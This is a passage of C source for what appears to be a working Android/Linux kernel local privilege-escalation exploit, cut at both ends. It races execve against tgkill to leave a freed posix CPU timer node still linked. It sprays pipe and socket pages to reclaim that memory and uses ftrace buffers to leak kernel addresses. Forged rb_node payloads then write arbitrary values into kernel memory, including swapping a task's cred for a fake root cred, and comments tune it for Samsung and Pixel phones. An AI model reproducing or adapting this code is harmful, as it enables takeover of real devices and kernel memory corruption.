            timer_delete(g_prefill[i]);
        free(g_prefill);
        g_prefill = NULL;
    }
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < 1024; i++)
        timer_create(CLOCK_MONOTONIC, &ev, &tmp[i]);
    for (int i = 0; i < 1024; i++)
        timer_delete(tmp[i]);
}

static int prepare_fragmented_range(void)
{
    size_t len = (size_t)VMA_COUNT * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;
    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
        return -1;
    for (unsigned long i = 0; i < VMA_COUNT; i++)
    {
        void *want = (char *)base + i * PAGE;
        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            return -1;
    }
    close(fd);
    g_frag_base = base;
    g_frag_len = len;
    return 0;
}

static int locker_fn(void *x)
{
    int prot = PROT_NONE;
    unsigned slot = (unsigned)atomic_fetch_add(&g_locker_cpu, 1);
    (void)x;
    pin(cpu_at(slot ? 3 : 1));
    while (!atomic_load(&g_go))
        sched_yield();
    atomic_fetch_add(&g_locker_started, 1);
    while (!atomic_load(&g_stop))
    {
        syscall(SYS_mprotect, g_frag_base, g_frag_len, prot);
        prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}
static int killer_fn(void *x)
{
    int tid, tgid;
    (void)x;
    pin(cpu_at(2));
    while (!(tid = atomic_load(&g_exec_tid)))
        sched_yield();
    tgid = atomic_load(&g_target_tgid);
    for (;;)
    {
        long r = syscall(SYS_tgkill, tgid, tid, 0);
        if (r < 0 && errno == ESRCH)
            break;
        sched_yield();
    }
    syscall(SYS_tgkill, tgid, tgid, SIGKILL);
    atomic_store(&g_stop, 1);
    _exit(0);
}
static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0)
        munmap(st, HELPER_STACK);
    return p;
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = {(char *)"", NULL};
    char *const envp[] = {NULL};
    (void)x;
    pin(cpu_at(2));
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1)
        _exit(117);
    if (read(g_ack_r, &ack, 1) != 1)
        _exit(118);

    for (int i = 0; i < NTIMERS; i++)
    {
        timer_t t;
        struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &t))
            _exit(120);
        if (i == VICTIM_IDX && timer_settime(t, 0, &dormant, NULL))
            _exit(121);
    }
    {
        int tid = (int)syscall(SYS_gettid);
        atomic_store(&g_exec_tid, tid);
        if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid))
            _exit(122);
    }
    /* Keep the target paused until the parent has captured V and armed the
     * spray; the free still has not happened at this point. */
    if (g_timer_go_r >= 0)
    {
        char tgo;

        if (read(g_timer_go_r, &tgo, 1) != 1)
            _exit(124);
    }
    atomic_store(&g_go, 1);
    while (atomic_load(&g_locker_started) < LOCKERS)
        sched_yield();
    for (volatile unsigned long i = 0; i < 5000000UL; i++)
        __asm__ volatile("" ::: "memory");
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    atomic_store(&g_target_tgid, (int)getpid());
    pin(cpu_at(2));
    if (prepare_fragmented_range())
        _exit(110);
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_vm_helper(locker_fn) < 0)
            _exit(111);
    if (spawn_vm_helper(killer_fn) < 0)
        _exit(112);
    sigemptyset(&set);
    sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL))
        _exit(114);
    for (;;)
        sched_yield();
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    struct timespec pause = {.tv_nsec = 200000};
    for (int i = 0; i < 25000; i++)
    {
        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid)
            return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void drain_spray(int fake);

static void park_forever(const char *why)
{
    logf("[!] %s -- parking without reap (zombie held)\n", why);
    fflush(stdout);
    /*
     * Stop the vm helpers before sleeping: the lockers spin mprotect loops
     * pinned to CPUs 1/3 and the killer spins tgkill on CPU 2, and a parked
     * parent never reaps them.  Left running they starve the softdog kthread
     * and the phone panics with "Software Watchdog Timer expired 100s"
     * a few minutes later.  g_stop ends the mprotect loop; exec_tid=1 makes
     * the killer's tgkill fail with ESRCH (no such tid in the target) so it
     * takes its exit path instead of spinning forever.
     */
    atomic_store(&g_exec_tid, 1);
    atomic_store(&g_stop, 1);
    /*
     * Release every spray page before sleeping.  A parked process holding
     * ~2GB of queued skb/pipe data starves kernel threads and the softdog
     * panics the phone ~100s later (verified twice in kmsg).  Freeing the
     * pages is safe here: caught payload pages are only needed until their
     * erase fires (run_plant drains those itself on every exit path), and
     * the one page that must survive -- the fake cred the root child runs
     * on -- is kept by the g_cred_live guard below.
     */
    if (!g_cred_live)
    {
        drain_spray(0);
        drain_spray(1);
    }
    /*
     * Survive the caller's teardown.  Shizuku kills the whole process
     * group when the UserService is unbound, and an interactive adb shell
     * sends SIGHUP on disconnect.  Either death reparents the held
     * zombies to init, which reaps them -- release_task() then runs
     * cleanup_timerqueue() on their stale nodes, which sit inside pages
     * the drain just freed and the allocator already handed out again.
     * That use-after-free write corrupts arbitrary live kernel data
     * (observed: system-wide app kills, damaged on-disk file metadata,
     * panic).  Detach into our own session and ignore the catchable
     * termination signals; only SIGKILL or the reboot that reverts
     * everything may end this holder.
     */
    signal(SIGTERM, SIG_IGN);
    signal(SIGHUP, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    (void)setsid();
    /* Mark the holder clearly: killing it may reap stale nodes. */
    (void)prctl(PR_SET_NAME, "timer-holder", 0, 0, 0);
    for (;;)
        pause();
}

/*
 * Stale timer node layout inside the reclaimed order-1 page.
 *   zero: parent=0 -> rb_erase writes 0 to target.
 *   fake: parent=node -> rb_erase writes node to target (task->cred); the
 *         fake cred fields are overlaid at the same offset by run_plant.
 */
static void build_payload(unsigned char *buf, size_t off,
                          unsigned long long parent, unsigned long long target)
{
    /*
     * Single node at `off` only.  The frag page_offset is 0 (verified in
     * disasm), so the node lands exactly at V+0x78.  Do NOT tile at a 0x18
     * stride in mode 2: the extra parent/target pairs land inside the fake
     * cred (egid/fsuid +0x18, session_keyring +0x58, process_keyring +0x60,
     * request_key_auth +0x70) and the child oopses the moment it reads its
     * cred.  A memset-0 remainder is safe: rb_next() on a zeroed node
     * returns NULL, so the posix-cpu-timers exit loop still terminates.
     */
    memset(buf, 0, (size_t)g_slab_size);
    *(unsigned long long *)(buf + off + 0x00) = parent;
    *(unsigned long long *)(buf + off + 0x10) = target;
}

static unsigned long long mode4_parent(unsigned long long page, size_t off)
{
    if (g_slab_size >= 0x2000ULL)
        return page + 0x1000;
    /* 4 KiB page: pick a side-effect slot away from the node/cred overlay. */
    return page + (off >= 0x800 ? 0x400 : 0xc00);
}

struct plant_res
{
    unsigned long long A;
    int ok;
    int retry;
};

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw,
                      unsigned long long static_target);

/*
 * Failed-plant zombie: the trigger's timer node is freed while still linked
 * ("stale"), so a reap would run timerqueue_del on reused memory.  Instead of
 * holding the zombie forever, make the reap safe first: posix_cpu_timers_exit
 * walks each queue via its rb_leftmost pointer and skips a queue whose
 * leftmost is NULL (verified in our vmlinux: LDR X20,[X19,#0x7A0]; CBZ).
 * Zero the three leftmost slots in the zombie's task_struct with zero plants,
 * then reap normally -- no zombie remains, so a dying holder can never hand
 * stale nodes to init's reaper.
 *
 * Three zero plants, each retried; if any cannot land the zombie is held
 * (g_held) exactly like before, so the old behaviour is the fallback.
 */
static int g_repairing;

/* loginuid read-back for the repair probe (world-readable, unlike
 * panic_on_warn which is root-only on Samsung builds). */
static long read_loginuid(pid_t p)
{
    char path[64], buf[32];
    int fd, n;

    snprintf(path, sizeof(path), "/proc/%d/loginuid", (int)p);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    n = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    return strtol(buf, NULL, 10);
}

static void repair_zombie(pid_t z, unsigned long long ztask,
                          unsigned char *raw, int tag)
{
    static const unsigned long long slots[3] = {
        /* queue leftmosts only: the posix_cpu_timers_exit walk reads the
         * leftmost first and skips the whole queue when it is NULL, so the
         * queue roots are never dereferenced -- zeroing them would just be
         * three extra (and failure-prone) plants per zombie. */
        OFF_TQ_LEFTMOST_0, OFF_TQ_LEFTMOST_1, OFF_TQ_LEFTMOST_2
    };

    if (!ztask || (ztask & 0x3f) || g_repairing || !g_slide_set)
    {
        logf("[-] plant%d zombie %d cannot repair (task=%#llx slide=%d) "
             "-- held\n",
             tag, z, ztask, g_slide_set);
        g_held++;
        return;
    }
    g_repairing = 1;
    {
        /*
         * Round-trip probe first: the repair writes are kernel writes we
         * cannot read back directly, and a "successful" plant is only a
         * heuristic.  The zombie's loginuid (task+OFF_TASK_LOGINUID) is
         * written through the same pipeline and read back through
         * /proc/<pid>/loginuid, which is world-readable (panic_on_warn is
         * root-only on Samsung builds and cannot serve as the probe).
         * Mode 4's value is fully predictable ((V & ~0x1fff) + 0x1000),
         * so the read-back is a byte-exact check of the pipeline; mode 0
         * then proves the zero write.  Without a verified probe the
         * zombie is never reaped: a reap with stale nodes is a guaranteed
         * kernel panic.
         */
        struct plant_res r;
        int a, ok = 0;
        long got;
        unsigned int want = 0;

        for (a = 0; a < 3 && !ok; a++)
        {
            memset(&r, 0, sizeof(r));
            run_plant(ztask + OFF_TASK_LOGINUID, 88, 4, &r, raw, 0);
            if (r.ok)
                ok = 1;
            else if (!r.retry)
                break;
        }
        if (ok)
        {
            unsigned long long v = r.A - 0x78;
            unsigned long long pg = v & ~g_slab_mask;
            size_t off = (size_t)((v & g_slab_mask) + 0x78);

            want = (unsigned int)(mode4_parent(pg, off) & 0xffffffffULL);
        }
        got = ok ? read_loginuid(z) : -1;
        if (!ok || got != (long)want)
        {
            g_repairing = 0;
            logf("[-] plant%d zombie %d probe (nonzero) unverified "
                 "want=%#x got=%ld -- held\n", tag, z, want, got);
            g_held++;
            return;
        }
        ok = 0;
        for (a = 0; a < 3 && !ok; a++)
        {
            memset(&r, 0, sizeof(r));
            run_plant(ztask + OFF_TASK_LOGINUID, 89, 0, &r, raw, 0);
            if (r.ok)
                ok = 1;
            else if (!r.retry)
                break;
        }
        got = ok ? read_loginuid(z) : -1;
        if (!ok || got != 0)
        {
            g_repairing = 0;
            logf("[-] plant%d zombie %d probe (zero) unverified "
                 "got=%ld -- held\n", tag, z, got);
            g_held++;
            return;
        }
    }
    for (int i = 0; i < 3; i++)
    {
        struct plant_res r;
        int a, ok = 0;

        for (a = 0; a < 3; a++)
        {
            memset(&r, 0, sizeof(r));
            run_plant(ztask + slots[i], 90 + i, 0, &r, raw, 0);
            if (r.ok)
            {
                ok = 1;
                break;
            }
            if (!r.retry)
                break;
        }
        if (!ok)
        {
            g_repairing = 0;
            logf("[-] plant%d zombie %d repair[%d] failed -- held\n",
                 tag, z, i);
            g_held++;
            return;
        }
    }
    g_repairing = 0;
    kill(z, SIGKILL);
    {
        int st = 0;

        if (waitpid(z, &st, 0) == z)
            logf("[+] plant%d zombie %d repaired+reaped (st=%#x)\n",
                 tag, z, st);
        else
            logf("[!] plant%d zombie %d reap failed\n", tag, z);
    }
}

static int stage_write(unsigned long long target, int mode,
                       const char *what, unsigned char *raw,
                       struct plant_res *out, unsigned long long static_target){
    struct plant_res r;

    /* Retries pick a fresh victim each time (run_plant re-selects), so more
     * attempts directly raise the success rate; a success costs one plant. */
    for (int attempt = 1; attempt <= 5; attempt++)
    {
        memset(&r, 0, sizeof(r));
        logf("[+] stage %s target=%#llx mode=%s attempt=%d\n", what, target,
             mode == 2 ? "fake" : "zero", attempt);
        run_plant(target, 1, mode, &r, raw, static_target);
        if (r.ok)
        {
            if (out)
                *out = r;
            return 0;
        }
        if (!r.retry)
        {
            logf("[-] stage %s failed\n", what);
            return -1;
        }
    }
    logf("[-] stage %s exhausted retries\n", what);
    return -1;
}

#define SPRAY_THREADS 10
#define SPRAY_SOCKS 4096
#define SPRAY_PRE 4000
/* Phase 2 fires after the parent already sees the victim page free; the
 * catch happens in phase 1's continuous writes (rate, not volume).  A few
 * thousand post writes are plenty of margin -- 20000 just churned 1.6GB of
 * skbs per plant and cost seconds across the chain. */
#define SPRAY_POST 3000
#define ORDER0_HOLD_MS 200
#define PIPE_SPRAY_N 128
#define PIPE_SPRAY_MAX 512
#define PIPE_PAGES_PER 4
static _Atomic int g_burst, g_burst2, g_stop_spray;
static int g_pool[SPRAY_SOCKS][2];  /* zero-mode plants; drained each time */
static int g_fpool[SPRAY_SOCKS][2]; /* mode-2 fake cred; never drained on success */
static int g_fpool_n;
static int g_pool_n;
static int g_rawfd[TRACE_CPUS] = {[0 ... TRACE_CPUS-1] = -1};
static _Atomic int g_spray_tids[SPRAY_THREADS];

struct spray_arg
{
    unsigned char *payload;
    int (*pool)[2];
    int pool_n;
    int sock_first, sock_count, cpu, idx;
};

static void ensure_pool(void)
{
    int snd = 16 << 20;

    if (g_pool_n)
        return;
    if (g_slab_order == 0)
    {
        /*
         * On an order-0 slab a 4 KiB pipe write allocates exactly one
         * order-0 page holding our payload and no skb/kmalloc companion
         * allocations, so every page_alloc from a spray thread is payload.
         * Store [0]=write end, [1]=read end to match the socket side.
         */
        for (int i = 0; i < SPRAY_SOCKS; i++)
        {
            int fds[2];

            if (pipe(fds))
                break;
            fcntl(fds[1], F_SETFL, O_NONBLOCK);
            fcntl(fds[0], F_SETFL, O_NONBLOCK);
            g_pool[i][0] = fds[1];
            g_pool[i][1] = fds[0];
            g_pool_n++;
        }
        for (int i = 0; i < SPRAY_SOCKS; i++)
        {
            int fds[2];

            if (pipe(fds))
                break;
            fcntl(fds[1], F_SETFL, O_NONBLOCK);
            fcntl(fds[0], F_SETFL, O_NONBLOCK);
            g_fpool[i][0] = fds[1];
            g_fpool[i][1] = fds[0];
            g_fpool_n++;
        }
    }
    else
    {
        for (int i = 0; i < SPRAY_SOCKS; i++)
        {
            if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
                break;
            setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
            setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
            g_pool_n++;
        }
        /*
         * Separate pool for the mode-2 fake-cred plant: its reclaimed page
         * holds the fake cred that task->cred points at, so it must never be
         * drained once the plant succeeds.  Every later zero-mode plant
         * drains only g_pool.
         */
        for (int i = 0; i < SPRAY_SOCKS; i++)
        {
            if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_fpool[i]))
                break;
            setsockopt(g_fpool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
            setsockopt(g_fpool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
            g_fpool_n++;
        }
    }
    if (!g_pool_n)
        park_forever("no spray pool");
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < TRACE_CPUS; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * A page_alloc for the victim pfn is only a hit if one of our spray threads
 * performed it.  A system allocation can take the freed page first; reaping
 * that node would treat the system page contents as an rb_node and panic.
 */
static int scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn)
{
    for (size_t i = 8; i + 12 <= n; i += 4)
    {
        int pid;

        if (u64(b, i) != pfn ||
            (int)u32(b, i + 8) != (int)g_slab_order)
            continue;
        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        pid = (int)u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&g_spray_tids[j]))
                return 1;
        if (g_slab_order == 0 && atomic_load(&g_pipe_sprayed) &&
            pid == g_main_tid)
            return 1;
    }
    return 0;
}

/*
 * Order-0 reclaim channel (GhostKey reclaim_pipe).  A pipe write of a 4KB
 * buffer allocates an order-0 pipe page holding our bytes.  V's freed
 * posix_timers_cache slab is order-1, so it splits into two order-0 pages in
 * the buddy; an order-0 pipe page then lands on the half containing the stale
 * node.  Copy a whole page with the fake node at the node's 4KB offset into
 * each pipe buffer.
 */
static int g_pspray[PIPE_SPRAY_MAX][2];
static int g_npspray;

/*
 * Diagnostic: dump every trace line mentioning the victim pfn so we can see
 * exactly which alloc/free touched V's page (order, pid) and whether it was
 * our spray's payload frag or something else.
 *
 * [trace] diagnostics commented out -- bring-up is done, the dump is pure
 * noise (and scans up to 200k trace lines per call).  Restore the body
 * below to re-enable.
 */
static void dump_victim_trace(unsigned long long pfn)
{
    (void)pfn;
    /*
    char line[768];
    char needle[40];
    FILE *f = fopen(TR "/trace", "r");
    int shown = 0, scanned = 0;

    if (!f)
        return;
    snprintf(needle, sizeof(needle), "pfn=%#llx", pfn);
    logf("[trace] --- events mentioning %s ---\n", needle);
    while (fgets(line, sizeof(line), f) && shown < 24 && scanned < 200000)
    {
        scanned++;
        if (strstr(line, needle))
        {
            logf("[trace] %s", line);
            shown++;
        }
    }
    fclose(f);
    logf("[trace] --- end (%d lines, scanned %d) ---\n", shown, scanned);
    */
}

static void pipe_spray_page(const unsigned char *page)
{
    if (g_slab_order == 0)
        atomic_store(&g_pipe_sprayed, 1);
    /* Create the pipes once; later calls only append pages (a full pipe
     * just returns EAGAIN, and re-calling pipe() on the same slot would
     * leak the old fds and their kernel pages). */
    int pn = g_slab_order == 0 ? PIPE_SPRAY_MAX : PIPE_SPRAY_N;
    int pp = g_slab_order == 0 ? PIPE_PAGES_PER * 2 : PIPE_PAGES_PER;

    if (!g_npspray)
    {
        for (int i = 0; i < pn; i++)
        {
            if (pipe(g_pspray[i]))
                break;
            fcntl(g_pspray[i][1], F_SETFL, O_NONBLOCK);
            fcntl(g_pspray[i][0], F_SETFL, O_NONBLOCK);
            g_npspray++;
        }
    }
    for (int i = 0; i < g_npspray; i++)
        for (int k = 0; k < pp; k++)
            if (write(g_pspray[i][1], page, 4096) != 4096)
                break;
}

static void pipe_spray(unsigned node_off, unsigned long long target)
{
    unsigned char page[4096];

    if (node_off + 24 > 4096)
        return;
    memset(page, 0, sizeof(page));
    {
        uint64_t *node = (uint64_t *)(page + node_off);

        node[0] = 0;
        node[1] = 0;
        node[2] = target;
    }
    pipe_spray_page(page);
}

/*
 * Free the pages one spray left queued.  Without this each plant attempt
 * pins ~1.5-2GB of skb data; the fake-mode stage writes (times retries)
 * then exhaust memory and the kernel panics with "System is deadlocked on
 * memory".  `fake` selects which pool to drain: the fake-cred pool may only
 * be drained on FAILED attempts (a success holds the live fake cred).
 */
static void drain_spray(int fake)
{
    static unsigned char sink[65536];
    int (*pool)[2] = fake ? g_fpool : g_pool;
    int n = fake ? g_fpool_n : g_pool_n;

    for (int i = 0; i < n; i++)
    {
        ssize_t rd;

        if (g_slab_order == 0)
        {
            do
                rd = read(pool[i][1], sink, sizeof(sink));
            while (rd > 0);
        }
        else
        {
            do
                rd = recv(pool[i][1], sink, sizeof(sink), MSG_DONTWAIT);
            while (rd > 0);
        }
    }
    if (!fake)
    {
        for (int i = 0; i < g_npspray; i++)
        {
            ssize_t rd;

            do
                rd = read(g_pspray[i][0], sink, sizeof(sink));
            while (rd > 0);
        }
    }
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    int pre = g_slab_order == 0 ? SPRAY_PRE * 2 : SPRAY_PRE;
    int post = g_slab_order == 0 ? SPRAY_POST * 2 : SPRAY_POST;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(cpu_at(a->cpu));
    while (!atomic_load(&g_burst) && !atomic_load(&g_stop_spray))
        usleep(200);
    if (atomic_load(&g_stop_spray))
        return NULL;
    if (g_slab_order == 0)
    {
        /*
         * Lazy RCU (rcu_nocbs=all + enable_rcu_lazy on 6.12 Pixel) can delay
         * the k_itimer slab free by seconds, so a one-shot burst exhausts
         * its pipe pool before the victim page is freed.  Keep allocating
         * order-0 payload pages for the whole scan window by filling each
         * pipe, holding it for ORDER0_HOLD_MS, then draining/refilling it.
         * The hold keeps a just-reclaimed victim page alive well past the
         * main loop's trace scan, so hit detection fires before recycling.
         */
        int sc = a->sock_count;
        int *qidx = malloc(sizeof(int) * (size_t)sc);
        long *qtime = malloc(sizeof(long) * (size_t)sc);
        unsigned char *sink = malloc(65536);
        int head = 0, qn = 0, next = 0;

        if (!sc || !qidx || !qtime || !sink)
        {
            free(qidx); free(qtime); free(sink);
            return NULL;
        }
        while (!atomic_load(&g_stop_spray))
        {
            if (qn < sc)
            {
                int s = next;
                int k = a->sock_first + s;
                int wrote = 0;

                next++;
                if (next >= sc)
                    next = 0;
                for (int pp = 0; pp < 64; pp++)
                {
                    ssize_t rr = write(a->pool[k][0], a->payload,
                                       (size_t)g_slab_size);

                    if (rr != (ssize_t)g_slab_size)
                        break;
                    wrote++;
                }
                if (wrote > 0)
                {
                    int slot = head + qn;

                    if (slot >= sc)
                        slot -= sc;
                    qidx[slot] = s;
                    qtime[slot] = now_ms();
                    qn++;
                    continue;
                }
            }
            if (qn > 0)
            {
                long now = now_ms();

                if (now - qtime[head] >= ORDER0_HOLD_MS)
                {
                    int s = qidx[head];
                    int k = a->sock_first + s;
                    ssize_t rd;

                    head++;
                    if (head >= sc)
                        head = 0;
                    qn--;
                    do
                        rd = read(a->pool[k][1], sink, 65536);
                    while (rd > 0);
                    for (int pp = 0; pp < 64; pp++)
                    {
                        ssize_t rr = write(a->pool[k][0], a->payload,
                                           (size_t)g_slab_size);

                        if (rr != (ssize_t)g_slab_size)
                            break;
                    }
                    {
                        int slot = head + qn;

                        if (slot >= sc)
                            slot -= sc;
                        qidx[slot] = s;
                        qtime[slot] = now_ms();
                        qn++;
                    }
                    continue;
                }
            }
            usleep(50);
        }
        free(qidx);
        free(qtime);
        free(sink);
        return NULL;
    }
    /* Phase 1 runs before the target execs; it catches an early free. */
    while (!atomic_load(&g_stop_spray) && w < pre)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(a->pool[k][0], a->payload, (size_t)g_slab_size);
        w++;
    }
    /* Phase 2 is released when the parent sees the victim page free. */
    while (!atomic_load(&g_burst2) && !atomic_load(&g_stop_spray))
        sched_yield();
    while (!atomic_load(&g_stop_spray) && w < pre + post)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(a->pool[k][0], a->payload, (size_t)g_slab_size);
        w++;
    }
    return NULL;
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw,
                      unsigned long long static_target)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    if (!g_main_tid)
        g_main_tid = (int)syscall(SYS_gettid);
    atomic_store(&g_pipe_sprayed, 0);
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    int ready_p[2], ack_p[2], tid_p[2], timer_go[2];
    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    /*
     * Trace from before the fork: copy_process()'s task_struct allocation is
     * what gives the failure path T's task address for the zombie repair.
     */
    trace_start();
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        trace_stop();
        return;
    }
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    close(timer_go[0]);
    g_timer_go_w = timer_go[1];
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        trace_stop();
        return;
    }
    /*
     * Capture T's task_struct allocation now, while the child is paused
     * before the 4096 timer_create storm.  Waiting for the timer loop risks
     * the fork record being overwritten in the per-CPU ring buffer on a busy
     * device, which previously left T_task=0 and the zombie unrepairable.
     */
    unsigned long long T_task = 0;
    int task_clones = 0;
    {
        long n0 = read_cpu(g_cpu, raw, 48u << 20);

        if (n0 > 0)
        {
            /*
             * The fork leader is replaced by exec_thread during the target's
             * non-leader execve (de_thread release_task()s the old leader),
             * so the task_struct that survives as the zombie is exec_thread's
             * one.  All helpers + exec_thread are cloned by the child itself
             * (trace pid = T), and exec_thread is the last clone.
             */
            task_clones = scan_task_allocs(raw, (size_t)n0, (int)T,
                                           &T_task, NULL,
                                           g_slide_set
                                               ? TASK_SITE_STATIC +
                                                     (unsigned long long)g_slide
                                               : 0);
            if (task_clones < 1 || !T_task || (T_task & 0x3f))
            {
                logf("[-] plant%d task capture ambiguous (n=%d task=%#llx)\n",
                     tag, task_clones, T_task);
                T_task = 0;
            }
        }
    }
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] exec tid not received\n");

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = read_cpu(g_cpu, raw, 48u << 20);
    logf("[plant%d] T=%d task=%#llx clones=%d\n", tag, T, T_task,
         task_clones);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        return;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base || g_slab_calibrated)
            base = g_base;
        if (!base || base < 0xffffff0000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            return;
        }
        g_base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        return;
    }
    V = kept[VICTIM_IDX];
    vslab = V & ~g_slab_mask;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~g_slab_mask) == vslab)
            slab_own++;
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~((1ULL << g_slab_order) - 1ULL);
    if (!g_slide_set || site0 != STATIC_TIMER_SITE + g_slide) {
        kill(T, SIGKILL); waitpid(T, NULL, 0); trace_stop();
        logf("[-] timer allocation site disagrees with verified profile\n");
        return;
    }
    /* Static target: resolve against the slide learned from this plant. */
    if (static_target)
        target = static_target + (unsigned long long)g_slide;

    unsigned long long page = V & ~g_slab_mask;
    {
        size_t off = (size_t)((V & g_slab_mask) + 0x78);

